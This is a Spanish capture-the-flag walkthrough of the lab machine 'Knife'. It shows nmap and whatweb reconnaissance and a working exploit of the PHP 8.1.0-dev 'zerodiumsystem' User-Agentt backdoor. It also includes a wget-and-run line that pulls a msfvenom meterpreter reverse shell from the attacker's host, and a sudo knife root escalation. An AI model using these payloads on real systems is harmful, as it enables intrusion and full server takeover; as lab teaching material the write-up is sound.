### 1. Reconocimiento

#### 1.1 Escaneo de puertos

Como primer paso, realizamos un escaneo de puertos con Nmap para identificar cuáles se encuentran abiertos en la máquina objetivo. Esto nos permite conocer qué servicios están disponibles y tener una idea inicial de por dónde podemos continuar.

```
nmap -p- --open -Pn -n -sS --min-rate 5000 $target
```

**Resultado:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Como podemos observar, encontramos dos puertos abiertos: el puerto **22**, correspondiente al servicio SSH, y el puerto **80**, utilizado por el servicio HTTP.

Ahora que conocemos los puertos disponibles, vamos a realizar un segundo escaneo para obtener más información sobre los servicios que se están ejecutando. Para esto utilizamos algunas opciones de Nmap que permiten identificar versiones y recopilar información adicional.

```
nmap -p- --open -Pn -n -sS --min-rate 5000 -sVC $target -oN scan
```

**Resultado:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 be:54:9c:a3:67:c3:15:c3:64:71:7f:6a:53:4a:4c:21 (RSA)
|   256 bf:8a:3f:d4:06:e9:2e:87:4e:c9:7e:ab:22:0e:c0:ee (ECDSA)
|_  256 1a:de:a1:cc:37:ce:53:bb:1b:fb:2b:0b:ad:b3:f6:84 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Emergent Medical Idea
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Con este segundo escaneo conseguimos identificar las versiones de los servicios. También observamos que la máquina utiliza Ubuntu y que el servidor web está funcionando con Apache.

Por ahora no encontramos información adicional que nos permita avanzar, así que continuaremos investigando el servicio web.

#### 1.2 Enumeración de HTTP

Como tenemos el puerto 80 abierto, vamos a centrarnos en el servicio web. Para obtener una primera idea de las tecnologías que utiliza, empleamos WhatWeb:

```
whatweb http://$target
```

**Resultado:**

```
http://10.129.115.20 [200 OK] Apache[2.4.41], Country[RESERVED][ZZ], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)], IP[10.129.115.20], PHP[8.1.0-dev], Script, Title[Emergent Medical Idea], X-Powered-By[PHP/8.1.0-dev]
```

Entre la información obtenida, nos llama la atención que la aplicación utiliza **PHP 8.1.0-dev** como lenguaje del lado del servidor.

Este dato es importante porque nos da una pista para continuar la investigación y buscar si existe alguna vulnerabilidad conocida relacionada con esa versión.

### 2. Explotación

Durante la investigación de la versión de PHP identificada anteriormente, encontramos información sobre una vulnerabilidad que afecta a determinadas compilaciones de PHP 8.1.0-dev.

Esta versión cuenta con una puerta trasera (_backdoor_) que puede permitir la ejecución remota de código (RCE).

Para comprender mejor su funcionamiento, tomamos como referencia el siguiente artículo:

[PHP 8.1.0-dev Backdoor RCE](https://flast101.github.io/php-8.1.0-dev-backdoor-rce/)

Con este hallazgo tenemos una posible vía para continuar la práctica y comprobar si la máquina es vulnerable.

#### 2.1 Comprobación de la vulnerabilidad

Para comprobar si la vulnerabilidad que encontramos realmente está presente, abrimos Burp Suite y capturamos la solicitud que se genera al acceder a la página principal de la aplicación.

<img src="/budahacksecurity/uploads/md_images/knife/knife1.png" style="max-width:100%; border-radius:8px;">

Al revisar la solicitud, podemos observar información relacionada con la versión de PHP que está utilizando el servidor. Esto nos permite continuar con la investigación de la vulnerabilidad identificada anteriormente.

Durante la revisión encontramos que la vulnerabilidad está relacionada con una modificación específica en el encabezado `User-Agent` de la solicitud HTTP.

```
User-Agentt: zerodiumsystem("whoami && id");
```

<img src="/budahacksecurity/uploads/md_images/knife/knife2.png" style="max-width:100%; border-radius:8px;">

Al realizar la prueba, observamos que la aplicación responde a la solicitud y devuelve información relacionada con los comandos enviados. Esto nos permite comprobar que existe una ejecución remota de código (RCE).

#### 2.2 Obtención de acceso remoto

Una vez comprobada la vulnerabilidad, continuamos con la práctica para evaluar el alcance del acceso que puede proporcionar dentro del sistema.

**1. Preparación del entorno**

Para esta etapa utilizamos Metasploit, una herramienta que permite trabajar con diferentes módulos de seguridad y gestionar las sesiones obtenidas durante una prueba.

```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=LHOST LPORT=LPORT -f elf -o reverse.elf
```

También preparamos nuestro entorno local para recibir y comprobar las conexiones generadas durante el laboratorio.

```
[msf](Jobs:0 Agents:0) exploit(multi/handler) >> run
[*] Started reverse TCP handler on 10.10.15.227:4444
```

En la consola podemos observar que el servicio de escucha se encuentra iniciado y esperando una conexión.

**2. Transferencia y ejecución**

Con el entorno preparado, continuamos con la etapa de transferencia del archivo generado durante la práctica.

Para ello, levantamos un servidor HTTP local utilizando PHP:

```
php -S 0.0.0.0:443
```

<img src="/budahacksecurity/uploads/md_images/knife/knife4.png" style="max-width:100%; border-radius:8px;">

```
User-Agentt: zerodiumsystem("wget http://10.10.15.227:443/reverse.elf -O /tmp/reverse.elf && chmod +x /tmp/reverse.elf && /tmp/reverse.elf");
```

En esta parte podemos observar el proceso de transferencia del archivo hacia la máquina objetivo.

Una vez realizada la prueba, revisamos nuestra consola para comprobar si se recibió alguna conexión.

<img src="/budahacksecurity/uploads/md_images/knife/knife5.png" style="max-width:100%; border-radius:8px;">

Finalmente, observamos que se estableció una sesión remota correctamente y conseguimos avanzar hacia la siguiente etapa de la práctica: la post-explotación.

### 3. Post-Explotación

#### 3.1 Escalada de privilegios

Ahora que tenemos acceso al sistema como el usuario `james`, nuestro siguiente objetivo será escalar privilegios para obtener acceso como `root`.

Para comenzar, revisamos los permisos que tiene el usuario mediante el siguiente comando:

```
sudo -l
```

Obtenemos el siguiente resultado:

```
Matching Defaults entries for james on knife:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

Como podemos observar, el usuario `james` tiene permitido ejecutar el binario `/usr/bin/knife` como `root` sin necesidad de proporcionar una contraseña.

Esto resulta interesante porque `knife` es una herramienta de Chef que, entre sus funcionalidades, permite ejecutar código Ruby directamente desde la terminal mediante la opción `exec` y el parámetro `-E`.

Aprovechando que podemos ejecutar esta herramienta con privilegios de administrador, utilizamos su funcionalidad para obtener una sesión con permisos de `root`:

```
james@knife:/$ sudo knife exec -E 'exec "/bin/bash"'
```

Una vez ejecutado el comando, conseguimos acceder a una terminal como `root`.

Para comprobar que la escalada se realizó correctamente, ejecutamos:

```
root@knife:/# id
uid=0(root) gid=0(root) groups=0(root)
```

**¿Qué ocurrió exactamente?**

`knife exec` permite ejecutar código Ruby. Dentro de ese código utilizamos `exec`, una función de Ruby que permite reemplazar el proceso actual por otro programa. En este caso, ejecutamos `/bin/bash`.

Como `knife` fue iniciado mediante `sudo` con los permisos de `root`, el nuevo proceso Bash también conserva esos privilegios.

De esta manera, conseguimos escalar privilegios desde el usuario `james` hasta `root`, completando así la máquina Knife.
